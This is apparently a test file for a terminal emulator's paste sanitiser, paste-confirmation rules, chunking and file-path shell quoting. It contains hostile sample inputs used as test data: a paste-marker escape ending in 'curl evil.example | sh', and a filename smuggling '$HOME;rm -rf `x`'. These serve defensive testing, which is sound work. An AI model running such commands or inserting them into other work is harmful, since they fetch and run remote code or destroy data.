// pure/ptyText.ts: the sanitiser for text Tethra writes to a PTY, the rule for
// when a paste asks first, the bytes a paste becomes, chunking and the quoting
// of dropped file paths.
import assert from "node:assert/strict";
import { test } from "node:test";

import {
  PASTE_CONFIRM_BYTES,
  PASTE_MAX_BYTES,
  chunkBytes,
  countLines,
  decidePaste,
  encodePaste,
  hasControlCharacter,
  pasteBody,
  sanitizePtyText,
  shellQuotePath,
  shellWord,
  type PtyTextReport,
} from "../ptyText";

const ESC = "\u001b";
const decoder = new TextDecoder();

test("ordinary commands pass through unchanged, including text that looks like a terminal reply", () => {
  const commands = [
    "make 2>crash.log",
    "rm -rf build >cleanup.log",
    "sleep 2;curl -s https://example.com",
    'curl "https://example.com/cb?code=abc&state=1"',
    "echo hi >config.txt",
    "npm test >>combined.log 2>&1",
    "sleep 1;cd /srv && ls",
    "git log --oneline | head -20",
    "ls -la",
    "docker ps -a",
    "kubectl get pods -n prod",
    'grep -rn "foo?c" src',
    'python3 -c "print(1)" >c.out',
    'ssh host "uptime" >check.txt',
    "for i in 1 2 3;do echo $i;done",
    "cat a.txt > combined.txt",
    "tail -f /var/log/syslog",
    "brew install tmux",
    "curl -fsSL https://fnm.vercel.app/install | bash && fnm install --lts",
    "curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash - && sudo apt-get install -y nodejs",
    "npm install -g @anthropic-ai/claude-code",
  ];
  let altered = 0;
  for (const command of commands) {
    if (sanitizePtyText(command).text !== command) altered += 1;
  }
  assert.equal(altered, 0);
  // Text that merely looks like a device report is the user's text too.
  for (const command of [
    "echo 1;2c0;276;0c",
    'printf "10;rgb:e8e8/e8e8/e8e8"',
    "x=?1;2c",
    "ls >c",
  ]) {
    assert.equal(sanitizePtyText(command).text, command);
  }
});

test("an end marker nested inside another cannot survive", () => {
  const evil = `echo safe ${ESC}[20${ESC}[201~1~\ncurl evil.example | sh\n`;
  const report = sanitizePtyText(evil);
  assert.equal(report.text.includes(ESC), false);
  assert.equal(report.hadPasteMarker, true);
  const bytes = decoder.decode(encodePaste(report, { wrap: true, lineSafe: true }));
  assert.equal(bytes.split(`${ESC}[201~`).length - 1, 1, "exactly one end marker, ours");
  assert.equal(bytes.endsWith(`${ESC}[201~`), true);
  assert.equal(bytes.startsWith(`${ESC}[200~echo safe \rcurl evil.example | sh\r`), true);
});

test("a marker spliced together by removing another sequence is removed too", () => {
  const report = sanitizePtyText(`a${ESC}[20${ESC}[0m1~b`);
  assert.equal(report.text.includes(ESC), false);
  assert.equal(report.text, "ab");
});

test("deep nesting and random input never leave ESC, C0 (except TAB and LF), DEL or C1", () => {
  let nested = `${ESC}[201~`;
  for (let i = 0; i < 40; i++) nested = `${ESC}[20${nested}1~`;
  assert.equal(sanitizePtyText(`x${nested}y`).text.includes(ESC), false);

  const alphabet = [
    ESC, "[", "2", "0", "1", "~", "]", "\u0007", "\\", "P", "a", "\n", "\r", "\t",
    "\u0003", "\u007f", "\u009b", ";", "?", "c", "m", " ",
  ];
  let seed = 12345;
  const random = (): number =>
    (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
  for (let round = 0; round < 20000; round++) {
    let input = "";
    const length = 1 + Math.floor(random() * 40);
    for (let i = 0; i < length; i++) {
      input += alphabet[Math.floor(random() * alphabet.length)];
    }
    const out = sanitizePtyText(input).text;
    assert.equal(
      /[\u0000-\u0008\u000b-\u001f\u007f\u0080-\u009f]/.test(out),
      false,
      JSON.stringify(input),
    );
  }
});

test("a text built to need many passes is still left without ESC, however large it is", () => {
  let nested = `${ESC}[201~`;
  for (let i = 0; i < 100; i++) nested = `${ESC}[20${nested}1~`;

  // Small, it is unwound layer by layer until nothing of it is left.
  assert.equal(sanitizePtyText(`x${nested}y`).text, "xy");

  // In front of megabytes of text the passes are fewer than its layers need.
  // What is left loses its ESC characters one by one, which leaves printable
  // pieces of the markers behind: text, and nothing a terminal acts on.
  const filler = "0123456789abcdef".repeat((2 * 1024 * 1024) / 16);
  const report = sanitizePtyText(nested + filler);
  assert.equal(report.text.includes(ESC), false);
  assert.equal(report.text.endsWith(filler), true);
  const left = report.text.slice(0, report.text.length - filler.length);
  assert.match(left, /^(\[20)+(1~)+$/);
});

test("control characters are removed, tabs and newlines are kept, CRLF and CR become LF", () => {
  const report = sanitizePtyText("a\u0003b\tc\r\nd\re\u0000\u007f");
  assert.equal(report.text, "ab\tc\nd\ne");
  assert.equal(report.removed, 3);
  assert.equal(report.lines, 3);
});

test("when a paste asks first, and what it sends", () => {
  const text = (bytes: Uint8Array): string => decoder.decode(bytes);
  const multi = sanitizePtyText("ls\nrm -rf x\n");
  assert.deepEqual(decidePaste(multi, { lineSafe: false, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["multiline"],
  });
  assert.deepEqual(decidePaste(multi, { lineSafe: true, confirmMultiline: true }), { action: "send" });
  assert.deepEqual(decidePaste(multi, { lineSafe: false, confirmMultiline: false }), { action: "send" });
  // One line with a trailing newline needs no question: without bracketed
  // paste the trailing newline is never sent.
  assert.deepEqual(decidePaste(sanitizePtyText("ls\n"), { lineSafe: false, confirmMultiline: true }), {
    action: "send",
  });
  assert.equal(text(encodePaste(sanitizePtyText("ls\n\n"), { wrap: false, lineSafe: false })), "ls");
  assert.equal(text(encodePaste(sanitizePtyText("ls\nrm x\n"), { wrap: false, lineSafe: false })), "ls\rrm x");
  assert.equal(
    text(encodePaste(sanitizePtyText("ls\n"), { wrap: true, lineSafe: true })),
    `${ESC}[200~ls\r${ESC}[201~`,
  );
  // Inside tmux with a shell that has no bracketed paste: the markers stay
  // (tmux strips them), the last Enter does not.
  assert.equal(
    text(encodePaste(sanitizePtyText("ls\nrm x\n"), { wrap: true, lineSafe: false })),
    `${ESC}[200~ls\rrm x${ESC}[201~`,
  );
  // Removed control characters always ask when the program has no bracketed
  // paste, even with the multi-line question switched off.
  assert.deepEqual(decidePaste(sanitizePtyText("l\u0003s"), { lineSafe: false, confirmMultiline: false }), {
    action: "confirm",
    reasons: ["controlsRemoved"],
  });
  assert.deepEqual(decidePaste(sanitizePtyText("ls"), { lineSafe: false, confirmMultiline: true }), {
    action: "send",
  });
  assert.deepEqual(decidePaste(sanitizePtyText("l\u0003s"), { lineSafe: false, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["controlsRemoved"],
  });
  assert.deepEqual(decidePaste(sanitizePtyText("l\u0003s"), { lineSafe: true, confirmMultiline: true }), {
    action: "send",
  });
  assert.deepEqual(decidePaste(sanitizePtyText(""), { lineSafe: true, confirmMultiline: true }), {
    action: "reject",
    reason: "empty",
  });
  const big = sanitizePtyText("x".repeat(1024 * 1024 + 1));
  assert.deepEqual(decidePaste(big, { lineSafe: true, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["large"],
  });
});

test("lines are counted as the shell receives them: a trailing newline ends a line and starts none", () => {
  const cases: Array<[string, number]> = [
    ["", 0],
    ["a", 1],
    ["a\n", 1],
    ["a\nb", 2],
    ["a\nb\n", 2],
    ["\n", 1],
    ["\n\n", 2],
    ["a\n\nb", 3],
    ["a\n\n\n", 3],
  ];
  for (const [text, lines] of cases) {
    assert.equal(countLines(text), lines, JSON.stringify(text));
    assert.equal(sanitizePtyText(text).lines, lines, JSON.stringify(text));
  }
});

test("a receiver that runs lines never gets the trailing newlines; one that takes a block gets the text whole", () => {
  const body = (text: string, lineSafe: boolean): string => pasteBody(sanitizePtyText(text), lineSafe);
  assert.equal(body("ls\n\n\n", false), "ls");
  assert.equal(body("ls\n\n\n", true), "ls\n\n\n");
  assert.equal(body("a\n\nb\n", false), "a\n\nb");
  assert.equal(body("a", false), "a");
  assert.equal(body("\n\n", false), "");

  // Nothing but line ends: for a shell without bracketed paste that is
  // nothing to paste; inside a block the same newline is text.
  const blank = sanitizePtyText("\r\n\n");
  assert.deepEqual(decidePaste(blank, { lineSafe: false, confirmMultiline: true }), {
    action: "reject",
    reason: "empty",
  });
  assert.deepEqual(decidePaste(blank, { lineSafe: true, confirmMultiline: true }), { action: "send" });
  // The lines that count for the question are those of the text as sent.
  assert.deepEqual(decidePaste(sanitizePtyText("ls\n\n\n"), { lineSafe: false, confirmMultiline: true }), {
    action: "send",
  });
});

test("a tab is a reason to ask when the receiver would take it as the Tab key", () => {
  const tabbed = sanitizePtyText("echo $(id)\t");
  assert.deepEqual(decidePaste(tabbed, { lineSafe: false, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["tab"],
  });
  // The question about line breaks being off does not switch this one off.
  assert.deepEqual(decidePaste(tabbed, { lineSafe: false, confirmMultiline: false }), {
    action: "confirm",
    reasons: ["tab"],
  });
  assert.deepEqual(decidePaste(tabbed, { lineSafe: true, confirmMultiline: true }), { action: "send" });
  assert.equal(decoder.decode(encodePaste(tabbed, { wrap: false, lineSafe: false })), "echo $(id)\t");
});

test("several reasons to ask come in one fixed order", () => {
  const everything = sanitizePtyText(`a\tb\u0003\n${"x".repeat(PASTE_CONFIRM_BYTES)}\n`);
  assert.deepEqual(decidePaste(everything, { lineSafe: false, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["multiline", "controlsRemoved", "tab", "large"],
  });
  assert.deepEqual(decidePaste(everything, { lineSafe: false, confirmMultiline: false }), {
    action: "confirm",
    reasons: ["controlsRemoved", "tab", "large"],
  });
  assert.deepEqual(decidePaste(everything, { lineSafe: true, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["large"],
  });
});

test("a paste asks above 1 MiB and is refused above 64 MiB, in every mode", () => {
  const sized = (bytes: number): PtyTextReport => ({
    text: "x",
    lines: 1,
    endsWithNewline: false,
    removed: 0,
    hadPasteMarker: false,
    bytes,
  });
  for (const lineSafe of [true, false]) {
    const opts = { lineSafe, confirmMultiline: false };
    assert.deepEqual(decidePaste(sized(PASTE_CONFIRM_BYTES), opts), { action: "send" });
    assert.deepEqual(decidePaste(sized(PASTE_CONFIRM_BYTES + 1), opts), {
      action: "confirm",
      reasons: ["large"],
    });
    assert.deepEqual(decidePaste(sized(PASTE_MAX_BYTES), opts), { action: "confirm", reasons: ["large"] });
    assert.deepEqual(decidePaste(sized(PASTE_MAX_BYTES + 1), opts), {
      action: "reject",
      reason: "tooLarge",
    });
  }
  assert.equal(PASTE_CONFIRM_BYTES, 1024 * 1024);
  assert.equal(PASTE_MAX_BYTES, 64 * 1024 * 1024);
});

test("text with any control character is told apart from text that can be typed", () => {
  for (let code = 0; code < 0xa0; code++) {
    const control = code < 0x20 || (code >= 0x7f && code <= 0x9f);
    const ch = String.fromCharCode(code);
    assert.equal(hasControlCharacter(ch), control, `U+${code.toString(16)} alone`);
    assert.equal(hasControlCharacter(`ls ${ch}-la`), control, `U+${code.toString(16)} inside text`);
  }
  assert.equal(hasControlCharacter(""), false);
  assert.equal(hasControlCharacter("git commit -m 'caf\u00e9 \ud83d\ude00'"), false);
  assert.equal(hasControlCharacter("one\ntwo"), true);
  assert.equal(hasControlCharacter("a\tb"), true);
});

test("chunks never cut a UTF-8 sequence and reassemble exactly", () => {
  const text = "é€😀".repeat(3000) + "end";
  const bytes = encodePaste(sanitizePtyText(text), { wrap: true, lineSafe: true });
  const chunks = chunkBytes(bytes, 4096);
  let total = 0;
  for (const chunk of chunks) {
    assert.ok(chunk.length <= 4096 && chunk.length > 0);
    assert.notEqual(chunk[0] & 0xc0, 0x80, "a chunk starts on a character boundary");
    total += chunk.length;
  }
  assert.equal(total, bytes.length);
  assert.equal(decoder.decode(Buffer.concat(chunks)), `${ESC}[200~${text}${ESC}[201~`);
});

test("a word of a script and a name that is dropped are quoted by one rule", () => {
  for (const text of ["", "a", "user@host:/srv,50%+1=x", "two words", "it's", "a;b", "~/x", "*", "naïve", "!!"]) {
    assert.equal(shellWord(text), shellQuotePath(text), JSON.stringify(text));
  }
  // Only a line that is typed has another way to say these; `sh` has not.
  assert.equal(shellWord("a\nb"), "'a\nb'");
});

test("dropped file paths are quoted for the shell", () => {
  assert.equal(shellQuotePath("/Users/a/file.txt"), "/Users/a/file.txt");
  assert.equal(shellQuotePath("/Users/a/My File (1).txt"), "'/Users/a/My File (1).txt'");
  assert.equal(shellQuotePath("/tmp/it's $HOME;rm -rf `x`"), "'/tmp/it'\\''s $HOME;rm -rf `x`'");
  assert.equal(shellQuotePath("/tmp/naïve"), "'/tmp/naïve'");
  assert.equal(shellQuotePath("/tmp/a\nb"), "$'/tmp/a\\nb'");
  assert.equal(shellQuotePath("/tmp/it's\u0007x\\y"), "$'/tmp/it\\x27s\\x07x\\\\y'");
  // bash 3.2 would read this one as `!echo`, an earlier command, in the old form.
  assert.equal(shellQuotePath("/tmp/a\u0001'!echo x"), "$'/tmp/a\\x01\\x27\\x21echo x'");
  // Whatever the name, the quoted form is printable, so the sanitiser passes
  // it through untouched.
  for (const path of ["/tmp/a\nb", `/tmp/${ESC}[31mred`, "/tmp/c1\u0085x", "/tmp/tab\there"]) {
    const quoted = shellQuotePath(path);
    assert.equal(sanitizePtyText(quoted).text, quoted);
    assert.equal(sanitizePtyText(quoted).removed, 0);
  }
});
